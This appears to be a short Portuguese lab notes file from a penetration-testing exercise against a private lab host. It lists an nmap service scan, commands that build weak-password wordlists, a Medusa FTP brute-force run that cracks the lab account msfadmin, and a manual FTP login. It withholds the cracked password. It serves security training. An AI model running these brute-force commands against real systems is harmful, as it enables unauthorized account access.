# Comandos registrados

Este arquivo reúne somente comandos que aparecem nas capturas recebidas.

## 1. Reconhecimento de serviços

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.102
```

Identifica serviços e versões nas portas selecionadas do host de laboratório.

## 2. Criação de listas — primeira versão registrada

```bash
echo -e "user\nadmin\nteste\nadmin123" > users.txt
echo -e "123456\npassword\nadmin\n12345\nsenha123" > passwords.txt
```

## 3. Criação das listas usadas no comando Medusa

```bash
echo -e "password\n123456\nsenha123\nWelcome123\nmsfadmin\nsenha" > senhas_fracas.txt
echo -e "usuario\nuser\nmsfadmin\nadmin\nadmin123" > usuarios.txt
```

## 4. Teste FTP com Medusa

```bash
medusa -h 192.168.56.102 -U usuarios.txt -P senhas_fracas.txt -M ftp -t 6
```

A captura mostra resultado positivo para a conta de laboratório `msfadmin`.

## 5. Validação manual FTP

```bash
ftp 192.168.56.102
```

A captura registra resposta de login bem-sucedido. A senha não é reproduzida neste arquivo.

## Observação

Os comandos acima foram transcritos das capturas. Os arquivos de wordlist e suas versões devem ser conferidos na máquina Kali antes de serem publicados como artefatos separados.
